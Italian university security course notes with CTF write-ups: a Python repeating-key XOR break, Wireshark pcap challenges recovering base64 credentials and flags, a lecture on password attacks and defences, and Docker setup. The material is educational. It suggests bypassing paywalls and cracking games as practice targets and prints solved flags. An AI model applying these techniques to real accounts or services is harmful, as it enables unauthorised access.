*There is a secret passcode hidden in the robot's "history of cryptography" module. But it's encrypted! Here it* *is, hex-encoded: encrypted.txt. Can you find the hidden passcode?*

*Hint:*

*Like the title suggests, this is repeating-key XOR. You should try to find the length of the key - it's probably* *around 10 bytes long, maybe a little less or a little more.* *\#Follow the following procedure*

*STEP 1: Key length identification* *\#1.1 set the key length to test* *\#1.2 shift the secret string by key\_length* *\#1.3 count the number of characters that are the same in the same position* *between the original secret and its shifted version* *\#1.4 take the highest frequency over different key length by repeating 1.1 - 1.3* *\#STEP 2. Cryptoanalysis*

In coppia a questo, come accennato dal testo, si presenta il file “encrypted.txt” con un lungo testo in esadecimale (es. di alcuni caratteri: 2AE6BD0B6ECE21162AF4B20C6CC2 e via così).

Soluzione \#the goal of this challenge is to leverage on the xor weaknesses. \#we can read the file first \#the file is in hex encoded; it could be good to bring it in a proper form \#we know that FF is 256, i.e., we can represent the text in a decimal format, \#where each number can be encoded in ascii *with open("encrypted.txt", 'r') as file:* *secret\_hex = file.read()* *def hex2dec(text):* *res = \[\]*

```
    for i in range(len(text)//2): # we take each couple of bytes and then convert into “int” in 16 bytes form
```

\#get the current pair of hex *curr = text\[i\*2:(i+1)\*2\]* \#convert to int the current paired two bytes string form and then express it in sixteen bytes each; \#this way, we can convert the 16-bit form into the 10-bit form required (hex to decimal) *res.append(int(curr, 16))* *return res* *secret = hex2dec(secret\_hex)* \#STEP 1: Key length identification \#shift string -\> it allows us the comparison \# To make a shift, we can split the text starting from the key length and then iterate to the end \# summing the iteration from the beginning up until the key length *def shift(text, key\_length):* *return text\[key\_length:\] + text\[:key\_length\]* \#freq counter \#we compare the original sentence with its shifted version \#we count the amount of same characters in the same position *def freq\_counter(s1, s2):* *freq = sum(\[1 for (x, y) in zip(s1, s2) if x == y\])* \# Note we sum one using a zip between s1 and s2 only if in the same position (so, to iterate on both) *return freq* \#test over different lengths. \#the hints suggests us that the length is circa 8. So, we look between \[5, +15\] *for kl in range(5, 16):* *print(f"Length:\\t{kl}\\tFreq:\\t{freq\_counter(secret, shift(secret, kl))}")* \#the highest value is with length = 8. \#STEP 2: Cryptoanalysis \#split the corpus in 8-chars’ lengths *def splitter(text, key\_length):* *res = \[\]* *for i in range(key\_length):* *res.append(text\[i::key\_length\])* \# we take the i-th char of each block \# then, we return a string split according to the parameter “key\_length” passed *return res* *secret\_ = splitter(secret, 8)* \# At this point, we split the string \#we need to define a method that show us the k-th most frequent character in \#a given string *from collections import Counter* *def k\_char(text, k):* \#use the counter Counter is an unordered collection where elements are stored as Dict keys and their \# count as dict value. Counter elements count can be positive, zero or negative integers. However, there is \# no restriction on its keys and values. Although values are intended to be numbers, but we can store \# other objects too. *freq = Counter(text)* \# We find the frequency of the text passed, counting how much it appears \# Here, we order the data collection like a list and then return a sorted list, using an iterable (the items \# of the frequency count), a function (made shortened thanks to lambda, which sets the “key” parameter) \#making it appear in reverse order *ordered = sorted(freq.items(), key=lambda x: x\[1\], reverse=True)*

```
    return ordered[k][0] # we can return the ordered elements, started from the first (this is like *ordered)
```

\#\# we can now see the top N frequent words \#print(k\_char(secret)) \#we now work on the Cryptoanalysis, based on each column of the matrix M\[secret//8 X 8\] \#we can first assume that the most common character in each column is the space ' '. *key\_sec = \[k\_char(secret\_\[0\], 0), k\_char(secret\_\[1\], 0), k\_char(secret\_\[2\], 0), k\_char(secret\_\[3\], 0),* *k\_char(secret\_\[4\], 0), k\_char(secret\_\[5\], 0), k\_char(secret\_\[6\], 0), k\_char(secret\_\[7\], 0)\]* \# What we are doing here is seeing the frequency of each of the eight characters of the secret \# given the position and then having a list of the frequency of each one \#xor the key: to do that, we use the kth character in the list and then XOR it with the space character *real\_key = \[k ^ ord(' ') for k in key\_sec\]* \#decode the secret *real\_message = ' '* \# Enumerate() method adds a counter to an iterable and returns it in a form of enumerating object. This \# enumerated object can then be used directly for loops or converted into a list of tuples using the list() \#method. Syntax enumerate(iterable, start=0) so, it iterates on secret *for i, c in enumerate(secret):* *key\_pos = i % 8* \# we then apply the XOR function as seen with “real\_key” but this time XORing the key in each position *real\_message+= chr(c ^ real\_key\[key\_pos\])* *print(real\_message)* \#your flag is: 8eb31c92334eac8f6dacfbaaa5e40294a31e66e0

Altra soluzione (scritta da me)

Si può anche confrontare un buon writeup (completo di spiegazione estesa anche del ragionamento logico completo) al link: https://ehsan.dev/pico2014/cryptography/repeated\_xor.html \#we do have a txt file and we're gonna read it *with open('encrypted.txt', 'r') as f:* *data = f.read()* *data=data.replace(' ', '').replace('\\n', '')* \#removing the \\n from the end of the line and converting to ascii \#we do know the file is hex encoded, so we decode its bytes into \#decimal format and then we convert it to ascii *def hex\_to\_dec(text):* *result=\[\]* \#we take each pair of bytes and convert it to decimal (2), looping into hex (16) *for i in range(0, len(text), 2):* \#taking each pair of bytes in the text and converting it to decimal *current=" ".join(text\[i:i+2\])* \#appending the result considering each pair corresponds to a byte in hex *result.append(int(current, 16))* *return result* *decoded\_data=hex\_to\_dec(data)* \#we decode the data (when printed, it seems like a map of integers) \#We have a repeated xor problem here, so we have to make a frequency \#analysis in order to understand which characters are the most frequent ones \#and then we can guess the key \#First, we have to guess the key length; infact, if the key is shorter than the message, \#the key will repeat itself many times in order to cover the whole message. \#So, after converting to integers, we duplicate the key and xor \#the message with the duplicated key. \#Step 1 - Key length identification (we know it's probably 10 bytes long) \#Here, we do need to make an educate guess using the frequency analysis and a shift function, \#just to play out with some different lengths *def shift(text, n):* *return text\[n:\] + text\[:n\]* \#we shift the text by n bytes and sum them together *def count\_same(a, b):* \#we count the same bytes in the text and simply return it *count=0* *for x, y in zip(a,b):* *if x == y:* *count+=1* *return count* *def guess\_key\_length(text, key\_length):* \#what we are doing here is making a range based on the key length \#then counting the same bytes in the text and making a shift of "n" bytes \#in order to try all of the possible combinations \#we return the key length with the highest count of same bytes \#the higher the count, the more likely the key length is correct

```
    return max(range(1, key_length), key=lambda n: count_same(text, shift(text, n)))
```

*print(guess\_key\_length(decoded\_data, 10))* \#we print the key length, which is 8 \#Up until here, we completed step (1) \#Step 2 - Cryptoanalysis \#We do know the key length, so we can guess the XOR is made with 8 bytes block in mind \#Remember that the key is repeated every 8 bytes within the text, \#so the idea is to take the most frequent characters every 8 bytes based on the key length *from collections import Counter* \#we import this in order to count the most frequent characters \#Given it should be English text, the most frequent characters would be \#e, t, a, o, i, n, s, h (in this order), thinking also ' ' (the space) should be the most frequent one \#Because XOR is its own inverse, we can find the key by XORing cipher text and known plain text \#(given a character, in whatever column it appears, given the fixed key length, the XOR always gives the \#same result). Thus we can find the key if we know the most common character in english and the most \#common character in the nth column. *def most\_frequent\_chars(text, key\_length):* \#we split the text into blocks of 8 bytes \#then we count the most frequent characters in each block \#and we return the result (*i::key\_length* represents every element of text in indexes from *i* to *key\_length*) *return \[Counter(text\[i::key\_length\]).most\_common(1)\[0\]\[0\] for i in range(key\_length)\]* \#we return the most frequent character (hence the (1)) in each block (given the key length) *key\_secure=most\_frequent\_chars(decoded\_data, 8)* *print(key\_secure)* \#we print the map of the most frequent characters in the text, split by 8 \#now, we need to find the key, which is the XOR of the most frequent characters and the plain text itself *real\_key = \[k ^ ord(' ') for k in key\_secure\]* \#decode the secret and print the flag *for i in range(len(decoded\_data)):* *decoded\_data\[i\] ^= real\_key\[i % len(real\_key)\]* \#we xor the data with the key given the 8 bytes key split *print(bytes(decoded\_data).decode('ascii'))* \#we print the final result (given it is the flag and all of the other text) as ascii

## Lezione 6: Autenticazione dell’utente/User authentication (Conti)

L'autenticazione dell'utente verifica l'identità di chi tenta di accedere a una rete o a una risorsa informatica, autorizzando un trasferimento di credenziali da uomo a macchina durante le interazioni su una rete per confermare l'autenticità dell'utente. Il termine si contrappone all'autenticazione automatica, che è un metodo di autenticazione automatizzato che non richiede l'input dell'utente.

Essa aiuta a garantire che solo gli utenti autorizzati possano accedere a un sistema, impedendo agli utenti non autorizzati di accedere e potenzialmente danneggiare i sistemi, rubare informazioni o causare altri problemi. Quasi tutte le interazioni tra esseri umani e computer, ad eccezione degli account guest e di quelli che si collegano automaticamente, prevedono l'autenticazione dell'utente. Autorizza l'accesso su reti cablate e wireless per consentire l'accesso a sistemi e risorse collegati in rete e a Internet.

L'autenticazione dell'utente è un processo semplice e si compone di due operazioni:

1) Identificazione. Gli utenti devono dimostrare chi sono.

2) Verifica. Gli utenti devono dimostrare di essere chi dicono di essere e devono dimostrare di essere autorizzati a fare ciò che stanno cercando di fare.

L'autenticazione dell'utente può essere semplice, come richiedere all'utente di digitare un identificativo univoco, come l'ID utente, insieme a una password per accedere a un sistema. Ma può anche essere più complessa, ad esempio richiedendo all'utente di fornire informazioni su oggetti fisici o sull'ambiente o persino di compiere azioni, come mettere un dito su un lettore di impronte digitali.

Un esempio di autenticazione:

- User real name: Alice Toklas
- User ID: ABTOKLAS
- Password: A.df1618hJb

Queste informazioni sono memorizzate in un sistema e solamente Alice può accedere con queste credenziali. Tuttavia, se non ben protette, gli attaccanti possono usare queste informazioni comunque. Ci sono 4 modi per autenticare l’identità di un utente, per esempio basato sull’individuo:

- Dati che conosce - ad es. password, PIN
- Dati che possiede - ad es. chiave, token, smartcard
- Dati che dimostrano chi è (biometria statica) - ad es. impronta digitale, retina
- Dati che dimostrano una caratteristica propria (biometria dinamica) - ad es. voce, firma

Essi possono essere usati insieme o in modo combinato e possono tutti fornire l’autenticazione all’utente e tutti hanno problemi. Un metodo classico di login sono i classici nome utente e password, confrontati dal sistema e poi confrontati per verificare corrispondano ai propri. Tramite l’ID dell’utente, si verificano i suoi privilegi.

Alcuni esempi di attacchi e vulnerabilità delle password:

- *Keystroke timing analysis*, in cui si legge la tempistica con cui i tasti vengono premuti e si analizza in millisecondi la misura con cui questi vengono usati. Similmente, si possono carpire informazioni sul movimento dei tasti da un punto di vista fisico.
- *URL Hijacking/Typosquatting*, partendo dal fatto che può succedere che un attaccante acceda fisicamente ad una macchina, magari usando un cavo invisibile e in qualche modo modificando le informazioni utente. In questo modo, mandiamo una mail con un link fasullo; così facendo, andando sulla pagina si ha l’URL corretto, ma la pagina ha un link finto e non sarebbe proprio riconoscibile. Similmente, usiamo il *tabnagging*, quindi sfruttiamo le vecchie schede per inserire link malevoli oppure lo *UI redressing/iFrame overlay*, per inserire link malevoli su bottoni/elementi grafici.
- *Offline dictionary attack*: l’attaccante ha la hash della password bersaglio e cerca di ottenerla, sulla base di password comuni o informazioni note sul bersaglio. Si deve cercare di proteggere queste informazioni, possibilmente nascondendole in un posto sicuro.
- *Specific account attack*: l’attaccante bersaglia un account specifico e cerca di indovinare la password corretta, sulla base di password comuni o informazioni note sul bersaglio. Come contromisura si possono introdurre dei meccanismi di *lockout*, quindi lasciare ad esempio escluso un utente dopo un certo numero di tentativi di accesso.
- *Popular password guessing*: l'aggressore prova le password più diffuse contro un'ampia gamma di account, sapendo che gli utenti tendono a scegliere password semplici, corte oppure ad inserire informazioni sensibili (affetti, amici, ecc.). Come contromisura, si cerca di non usare password comuni (possibilmente anche autogenerate, quindi usando un meccanismo che cerca di creare di un’apposita lunghezza scelta con o senza caratteri speciali, già prestabilita) o evitando di usare sottosequenze/pattern di caratteri utili.
- *Workstation hijacking/dirottamento della stazione di lavoro*: L'aggressore aspetta che una workstation sia incustodita, al fine di prenderne possesso. Come contromisura, oltre a meccanismi di log-out automatici, si cerca di individuare comportamenti anomali (accessi strani, lasciare fuori l’utente dopo un certo tempo, ecc.).
- *Exploiting user mistakes/Sfruttare gli errori degli utenti*: Gli utenti tendono ad annotare le password Ad esempio, post-it vicino al dispositivo protetto e tendono ad avere dispositivi con password preconfigurate. Come contromisura, si deve cercare di istruire gli utenti (invitandoli ad adottare dei comportamenti tali da non diffondere informazioni utili all’esterno) ed usare meccanismi di autenticazione combinata (es. password e token).
- *Exploiting multiple password uses*: Gli utenti tendono ad usare la stessa password (o password simili) in diversi sistemi. Se un attaccante indovina la password, può danneggiare molti sistemi. Come contromisura, si cerca anche qui di addestrare gli utenti a non adottare comportamenti vulnerabili (scegliendo password diverse e magari autogenerate ad esempio) e proibire il riutilizzo della password sui vari sistemi.
- *Password spraying attack*, per cui l'hacker tenta di autenticarsi utilizzando la stessa password su vari account prima di passare a un'altra password. Lo spraying di password è più efficace perché la maggior parte degli utenti di siti web imposta password semplici e la tecnica non viola le politiche di blocco poiché utilizza diversi account. Gli aggressori orchestrano lo spraying di password soprattutto nei siti Web in cui gli amministratori impostano una password standard predefinita per i nuovi utenti e gli account non registrati.
- *Electronic monitoring*: Se la password è comunicata tramite una rete, l’attaccante usa lo *sniffing* (si pone in ascolto sulla rete, cerca di carpire informazioni dai pacchetti sulla rete per rubare la password). Come contromisura, si cerca di usare canali sicuri/protetti anche da cortocircuiti oppure fisicamente buoni.
- *Session hijacking*, quindi accedere in automatico ad una macchina in quanto già autenticati; meccanismi di log-off automatico. Anche per questo, si può usare l’*autenticazione a più fattori*. Se abilitata sul vostro account, un potenziale hacker può inviare una richiesta di accesso al vostro account solo al secondo fattore (normalmente, si tratta di un messaggio/notifica/dispositivo fisico). Gli hacker non avranno probabilmente accesso al vostro dispositivo mobile o all'impronta digitale, il che significa che saranno bloccati dal vostro account.
- *RDP Hacking (Remote Desktop Protocol*), facilmente ottenibile tramite manipolazione della rete, specie se non sicura oppure sfruttando buchi a livello di aggiornamento del software.

Siti ed indicazioni utili sulle password

- Have I Been Pwned: https://haveibeenpwned.com/
- Le password più comuni (classiche, *password* oppure *123456*): https://blog.dashlane.com/tenmost-common-passwords/
- Sapendo tutte le password comuni, proviamo una bruteforce
- Usare un *password manager* (Bitwarden che consiglio personalmente) per salvarle tutte. Non usare file locali, Chrome per salvarle o applicazioni simili, file esterni o un quaderno per scriverle; è tutto molto scomodo e poco scalabile
- Le password non sono mai salvate in chiaro; in questo modo, il sysadmin/amministratore di sistema non saprà/non vedrà la password per quanto gestisca. Similmente, le password non spesso vengono cambiate; qualsiasi computazione si sia calcolata, è bene riutilizzarla per futuri calcoli.
- Esistono attacchi e challenge che sfruttano le password più comuni, tramite file cosiddetti “rockyou”, che contengono proprio quelle più comuni

Un meccanismo utilizzato sono le *hashed passwords*, quindi l’utente crea una nuova password ed essa viene combinata con un *salt* (dato random usato come input aggiuntivo di una *one-way function*, quindi una funzione facile da computare su ogni input ma difficile da invertire su un input casuale; essa permette di realizzare una funzione hash su dati, password o passphrase (insieme di parole/stringhe alfanumeriche usate per autenticazione)). L’ID, la password con la hash e il salt sono salvati su un file (password file) e queste funzioni hash sono designate per essere lente. Grazie al *salt*, per esempio un numero casuale, si complica il fatto di poter rubare la password.

Gli hash, quando vengono utilizzati per la sicurezza, devono essere lenti. Una funzione hash crittografica utilizzata per l'hashing delle password deve essere lenta da calcolare perché un algoritmo calcolato rapidamente potrebbe rendere più fattibili gli attacchi di forza bruta, soprattutto con la rapida evoluzione della potenza dell'hardware moderno. È possibile ottenere questo risultato rendendo lento il calcolo dell'hash utilizzando molte iterazioni interne o rendendo il calcolo intensivo della memoria.

Una funzione hash crittografica lenta

![Image on page 54, not described yet](images/a9ca458bb438.webp)

ostacola questo processo, ma non lo blocca, poiché la velocità di calcolo dell'hash interessa sia gli utenti intenzionati che quelli malintenzionati. È importante raggiungere un buon equilibrio tra velocità e usabilità delle funzioni di hashing. Un utente ben intenzionato non avrà un impatto notevole sulle prestazioni quando tenta un singolo login valido.

Usiamo un salt per tre ragioni principali:

1) Prevenire la duplicazione delle password (se due utenti usano una stessa password, dei salt 2) Aumentare la difficoltà degli attacchi a dizionario (se il salt ha bb bit, allora il fattore sarà 2bb differenti possono produrre password diverse)

3) Impossibile capire se la persona usa la stessa password in più sistemi

Alcuni attacchi comuni di *password cracking* sono i seguenti:

- Attacchi a dizionario Provare ciascuna parola in un dizionario su un hash di un password file, provando tutte le password comuni e, se non ci sono corrispondenze, proviamo ogni possibile modifica (numeri, punteggiatura). Esse sono costose computazionalmente
- Rainbow table attack È un metodo di cracking delle password che utilizza una tabella speciale (una "tabella arcobaleno") per decifrare gli hash delle password in un database. Le applicazioni non memorizzano le password in chiaro, ma le criptano utilizzando degli hash. Dopo che l'utente inserisce la propria password per accedere, questa viene convertita in hash e il risultato viene confrontato con gli hash memorizzati sul server per cercare una corrispondenza. Se corrisponde, l'utente viene autenticato e può accedere all'applicazione. La tabella arcobaleno si riferisce a una tabella precompilata che contiene il valore hash della password per ogni salt utilizzato durante il processo di autenticazione. Se gli hacker hanno accesso all'elenco degli hash delle password, possono decifrare tutte le password molto rapidamente con una tabella arcobaleno.

Infatti, gli utenti potrebbero scegliere password corte (facilmente indovinabili e i sistemi solitamente rifiutano password corte) oppure password indovinabili (quindi, gli attaccanti usano una lista di password similari, impiegandoci un’ora sui sistemi più veloci, con un solo successo per rubare i dati).

Similmente, usando vari metodi per accedere (carte di credito, carte magnetiche, SIM, smart card, ecc.) o caratteristiche biologiche (firma, retina, voce, ecc.).

Per quanto riguarda l’uso di *memory card*, esse memorizzano ma non elaborano i dati.

Normalmente sono delle carte a banda magnetica, ad esempio carta bancaria con una scheda di memoria elettronica, utilizzata da sola per l'accesso fisico, Può anche essere usata con password/PIN per l'uso del computer.

Gli svantaggi delle schede di memoria sono:

- Necessitano di un lettore speciale (che aumenta il costo della soluzione di sicurezza). soluzione di sicurezza)
- Problemi di perdita del token (non possiamo fidarci degli utenti)
- Insoddisfazione dell'utente (non è totalmente approvato dagli utenti)

Le autenticazioni possono essere in locale o da remoto e, ovviamente, farlo su una rete può portare a vari problemi di intercettazione, replay (riutilizzo), ecc. Generalmente si usa la sfida-risposta:

- L'utente invia l'identità
- un numero casuale rr (detto anche nonce)
- L'host risponde con:
- • Una funzione hash ℎ
- L'utente calcola ff(rr, ℎ(PP)) e invia di nuovo
- Una funzione f

L'host confronta il valore dell'utente con il proprio valore calcolato, se corrisponde l'utente si autentica

- Protegge da una serie di attacchi

Possono essercene diverse: scan delle impronte digitali, autenticazione vocale, tramite il volto, OTP (codici temporanei/*One-Time Passcodes*, unici e legati ad un singolo account).

1) Sniffing: Testo, aiuti e soluzione

Testo

*We sniffed a sensible http traffic.*

*Can you identify the password?*

*The attacked service is called bashNinja.*

*Hint. Use Wireshark.*

Ci viene dato un file in formato “.pcap”, che intende “packet capture”, normalmente usato da Wireshark, famoso *packet sniffer*, strumento di base per osservare i messaggi scambiati tra entità di protocollo. Come suggerisce il nome, esso copia passivamente (ossia “sniffa, annusa”) i messaggi che vengono inviati e ricevuti dal vostro computer; inoltre, mostra i contenuti dei vari campi di protocollo e dei messaggi catturati. Un packet sniffer è una entità passiva: osserva i messaggi inviati e ricevuti dalle applicazioni e dai protocolli in esecuzione sul vostro computer, ma non manda mai egli stesso dei pacchetti. Allo stesso modo, i pacchetti che riceve non sono mai stati inviati esplicitamente al packet sniffer. Al contrario, il packet sniffer riceve una copia dei pacchetti che sono spediti/ricevuti dalle applicazioni e dai protocolli in esecuzione. Esso usa:

- Una libreria di cattura dei pacchetti, copiando ogni frame a livello di collegamento
- Un analizzatore di pacchetti, che esamina il contenuto di ciascuno di questi

Si noti che in Windows viene anche installato Npcap, libreria e driver per cattura di pacchetti, quando si usa Wireshark.

Aiuti:

1) We first filter the packets by http (see the bar with "App a display filter").

As filter, type "http". By inspecting the "Hypertext transfer protocol", you might find the flag.

2) We reduced the traffic. In this small set of packets, we can see some request of authentications (Info "GET / HTTP/1.1."). One of these packets has been accepted (see its following packet).

Soluzione

Il suggerimento richiama l'uso di Wireshark.

Per prima cosa filtriamo i pacchetti per http (vedi la barra con "Apri un filtro di visualizzazione").

Come filtro, digitare "http".

Abbiamo ridotto il traffico. In questo piccolo set di pacchetti, possiamo vedere alcune richieste di autenticazioni (Info "GET / HTTP / 1.1."). Uno di questi contenuti è stato accettato (vedere il pacchetto seguente).

![Image on page 57, not described yet](images/6b0aa1346966.webp)

Ispezionando il campo "Hypertext Transfer Protocol", possiamo notare il campo Autorizzazione. Qui contiene la nostra bandiera all'interno delle credenziali, in una stringa strana: “Basic YmFzaE5pbmphOmZsYWd7aGVscC1tZS1vYml3YW59”

Decodificando la seconda stringa, visibilmente sospetta, da base64, si ottiene la flag: *flag: "bashNinja:flag{help-me-obiwan}"*

2) Gforce: Testo, aiuti e soluzioni

Testo

*While losing some time on the Internet you fell on an old blog-post about conspiracy theories...*

*A self-proclaimed hacker attached a network capture in a comment of this post telling that he will be* *\`0xdeadbeef\` before finishing the work.*

*Even if the job seems risky you cannot help it, you wanna look at it... the adventure begins...*

Similmente a prima, viene dato un file “pcap” che in questo caso è “exfil.pcap”.

Aiuti:

1) Thanks to this tool we can easily see that, in this communication, only 2 protocols are involved (ARP and TCP), and 2 IPs as well (192.168.56.1 and 192.168.56.102).

To have a better overview of the communication, we can go to “analyze / follow / TCP stream ”, and this screen will show all the messages.

2) Search for a base64 message.

Soluzione

In questo file ci viene chiesto di trovare informazioni sensibili all'interno di un flusso di pacchetti di traffico. Ci viene dato un file "pcap", che può essere aperto con Wireshark. Possiamo quindi aprirlo e lo schermo dovrebbe assomigliare al seguente:

![Image on page 58, not described yet](images/2d570c3d191c.webp)

Grazie a questo strumento possiamo facilmente vedere che, in questa comunicazione, sono coinvolti solo due protocolli (ARP e TCP) e anche 2 IP (192.168.56.1 e 192.168.56.102).

Per avere una migliore panoramica della comunicazione, possiamo andare su "Analizza-Analyze /Segui - Follow/Flusso TCP/TCP Flow", e questa schermata mostrerà tutti i messaggi TCP (tecnica utile per analizzare genericamente ogni pacchetto).

Inoltre, utile usare i filtri display (per esempio, la stessa barra di ricerca che evidenzio nel disegno; in alcuni casi, è la soluzione migliore.

In questo caso, analizzando qualche messaggio, si nota qualcosa di sospetto all’interno del pacchetto 369, facendoci notare che i dati devono essere multipli di 4: questo ci suggerisce che, forse, dovremmo guardare qualcosa in base64.

![Image on page 58, not described yet](images/c2ed52e4503d.webp)

Andando poco più in là, nel pacchetto con id 377 si nota una chiara stringa in

![Image on page 59, not described yet](images/072611674c2a.webp)

base64, visibile dal doppio uguale nel padding (immagine a lato).

Nello specifico, abbiamo questa stringa base64:

*SU5TQXtjMTgwN2EwYjZkNzcxMzI3NGQ3YmYzYzY0Nzc1NjJhYzQ3NTcwZTQ1MmY3N2I3ZDIwMmI4MWUxN* *DkxNzJkNmE3fQ==*

Quando tradotta, ci darà la flag:

```
INSA{c1807a0b6d7713274d7bf3c6477562ac47570e452f77b7d202b81e149172d6a7}
```

3) Remote Media Controller: Testo, aiuti e soluzione

Testo

*Caasi Vosima organized a party last night to show is new high-tech house to his friends, yet something went* *wrong with the multimedia player and the music was turned off.*

*It took some time to restart the music player and the party was like frozen for a moment. Caasi was able to* *recover some information collected just before the crash.*

*Help Caasi to find out what happened !*

Ancora una volta, abbiamo un file *pcap* chiamato “remote-media-controler.pcap” da analizzare.

Soluzione

Abbiamo un file contenente il traffico prima del crash del player multimediale. Possiamo ordinare i pacchetti sulla base dela loro lunghezza (cliccando su Length/Lunghezza sono ordinati in maniera crescente) e trovare un pacchetto con lunghezza uguale a circa 4K (in fondo a tutti i pacchetti).

Ogni pacchetto è costituito da poche informazioni, principalmente *PLAY*, *QUIT*, *OK*.

Se guardiamo il contenuto (non ci sono tanti pacchetti e non ci si mette molto), troviamo il pacchetto 52 chiaramente in forma base64:

![Image on page 59, not described yet](images/92884d88794b.webp)

Scorrendo tutto verso il basso nello stesso pacchetto appena indicato, inoltre, possiamo trovare una serie di stringhe di intermezzo e alcuni caratteri esadecimali con scritto infine “flag.txt”,

![Image on page 60, not described yet](images/e585d8b296ef.webp)

facendo ulteriormente intuire che potrebbe servirci.

Possiamo decodificarlo da base64... ma niente. Tuttavia, se si guarda bene, si riottiene una stringa base64 (dopo la prima decodifica, si ha ancora una stringa con un insieme di ==). Quindi, si riprova esattamente 5 volte e il risultato è il seguente:

```
Good job! You found the flag: INSA{TCP_s0ck3t_4n4lys1s_c4n_b3_fun!}
```

## Lezione 7: Introduzione alle vulnerabilità del web/Introduction to Web

## Vulnerabilities (Conti)

L'hacking è un tentativo di sfruttare un sistema informatico o una rete privata all'interno di un computer. In parole povere, è l'accesso o il controllo non autorizzato dei sistemi di sicurezza delle reti informatiche per scopi illeciti.

Per descrivere meglio l'hacking, occorre innanzitutto comprendere gli hacker. Si può facilmente supporre che siano intelligenti e altamente esperti di computer. In realtà, violare un sistema di sicurezza richiede più intelligenza e competenza che crearne uno. Non esistono regole ferree che ci permettano di classificare gli hacker in comparti ordinati.

Tuttavia, nel linguaggio informatico generale, distinguiamo tra:

- *white hat*, che violano i propri sistemi di sicurezza per renderli più a prova di hacker. Nella maggior parte dei casi, fanno parte della stessa organizzazione
- *black hat*, che violano il sistema per prenderne il controllo a fini personali. Possono distruggere, rubare o addirittura impedire agli utenti autorizzati di accedere al sistema. Lo fanno trovando scappatoie e punti deboli nel sistema. Alcuni esperti informatici li chiamano cracker anziché hacker.
- *grey hat*, persone curiose che hanno competenze informatiche appena sufficienti per poter entrare in un sistema e individuare potenziali falle nel sistema di sicurezza della rete. Essi differiscono dai black hat nel senso che i primi informano l'amministratore del sistema di rete delle debolezze scoperte nel sistema, mentre i secondi cercano solo guadagni personali. Tutti i tipi di hacking sono considerati illegali, tranne il lavoro svolto dai white hat hacker.

Fatte queste permesse, il *difensore/defender* è colui che ha sviluppato un sistema bersaglio, una persona normale magari con più esperienza ma spesso non un esperto di sicurezza. Ciò che spesso accade è che chi sviluppa un sistema non si concentra sulla sua sicurezza, ma dà la priorità a:

- funzionalità: il sistema fa ciò che deve fare
- prestazioni: il sistema è efficiente

Se la sicurezza è un aspetto secondario, iniziano i problemi. L’obiettivo è come visto fino ad ora con le challenge, quindi il metodo *capture the flag/CTF*. Come procedere?

- Raccogliere quante più informazioni possibili sul bersaglio (sistema operativo, linguaggio usato, protocolli, servizi, ecc.)
- Per ciascun componente possiamo trovare (grazie al Web) le vulnerabilità, sia di programmi, di linguaggi di programmazione oppure di strumenti utilizzati

Esempio di strumenti da poter sfruttare (exploit):

- Siti che non permettono di leggere tutti gli articoli, chiedendoci di aggiornare l’account ad un piano premium Cerchiamo di ottenere accesso infinito ai suoi contenuti
- Giochi che ci piacciono Cerchiamo di ottenere accessi a contenuti non previsti normalmente/zone non accessibili/craccarlo e poter avere accesso a contenuti non normalmente disponibili
- Siti internet Tramite lo strumento “Ispeziona” presente nei browser

*Come usare Docker su Windows*

Indicazioni di massima dal link: https://linuxhint.com/run-sh-file-windows/

- Attivare la modalità Sviluppatori di Windows
- Installare tra le funzionalità aggiuntive Windows Subsystem for Linux e spuntare su ON
- Installare Ubuntu da Windows Store (es. versione 22.02)
- Installare Docker Desktop
- Attivare la CLI di Linux con il comando "bash" (Non serve attivare sudo dockerd in quanto Docker Desktop attiva già il daemon di per sé)
- *sudo chmod -R +rx ./*
- *sudo docker\_run.sh*
- *sudo docker\_build.sh*

*Come usare Docker su Ubuntu*

- *sudo apt update*
- *sudo apt install apt-transport-https ca-certificates curl software-properties-common*
- *curl -fsSL https://download.docker.com/linux/ubuntu/gpg \| sudo apt-key add –*
- *sudo add-apt-repository "deb \[arch=amd64\] https://download.docker.com/linux/ubuntu focal* *stable"*
- *sudo apt install docker-ce*

*Come usare Docker Compose su Windows/Ubuntu* (Avendo attivato Linux Subsystem e dopo aver installato Ubuntu)

Indicazioni di massima dal link: https://www.digitalocean.com/community/tutorials/how-to-install-and-use-docker-compose-on-ubuntu- 20-04

- *sudo curl -L "https://github.com/docker/compose/releases/download/1.29.2/docker-compose-* *\$(uname -s)-\$(uname -m)" -o /usr/local/bin/docker-compose*
- *sudo chmod +x /usr/local/bin/docker-compose*
- *docker-compose --version*
- (Spostandosi nella cartella di interesse)
- *docker-compose up*

## Esercizi Lezione 7

1) Ajax Not Soap: Testo e soluzione

Da questo esercizio, cominciano a comparire dei file Docker. Per farla molto corta, usano dei file chiamati container, i quali permettono di definire e scaricare un’applicazione pronta all’uso con un semplice script di configurazione (Dockerfile) appositamente scritto.

Testo *\# Ajax Not Soap* *\#\# Description*

*Javascript is checking the login password off of an ajax call, The verification is being done on the client side.*

*making a direct call to the ajax page will return the expected password*

*RULES = you don't have access to the 'web' folder.*

*Be sure that the entire folder has the right permissions.*

*To do it, open the terminal and write* *chmod -R +rx ./*

*REMEMBER: do this operation for every exercise.*

*To execute the exercise, do the following on the terminal* *sudo ./docker\_build.sh* *and then* *sudo ./docker\_run.sh*

*Check inside docker\_run the ip:port to use (in this case 127.0.0.1:8085)*

Quindi, ciò che occorre fare è: (lo ripeterò nei vari esercizi, mettendo di volta in volta l’indirizzo IP a cui collegarsi, normalmente visibile, quando non indicato dall’esercizio, direttamente dal daemon Docker da terminale \[tramite il comando *sudo* *docker ps*\])

- *chmod -R +rx ./* (imposta il permesso di lettura ed esecuzione, includendo tutte le sottodirectory con *-R*, che significa *Recursive* \[dentro tutte le sottocartelle\] partendo dal percorso attuale, qualunque esso sia, con *./*)
- In un’altra finestra di terminale (diversa da quella dei successivi comandi) *sudo dockerd* In questo modo, si attiva il daemon di Docker. Deve rimanere aperta questa finestra. (Basta farlo una volta sola, resta attivo dopo)
- *sudo ./docker\_build.sh*
- *sudo ./docker\_run.sh* (lasciare aperta questa finestra)
- Connettersi in un browser all’indirizzo *http://127.0.0.1:8085 (attenzione che è http e non https; così* *per tutti quegli indirizzi localhost come questo)*
- Si può sempre inserire *localhost:port* al posto di *http:/127.0.0.1:port*
- Se si inserisse come HTTPS, si evidenzi tutto l’indirizzo dalla barra apposita e lo si reincolli nella stessa barra; quando questo accade, è tutto evidenziato in azzurro e, in questo modo, si riesce a scrivere HTTP e non HTTPS
- Per vedere i container attivi e scoprirne l’indirizzo IP *sudo docker ps*

Caso errore comune: *Docker - Name is already in use by container “id”*

- Usare *sudo docker system prune* per uccidere tutti i container

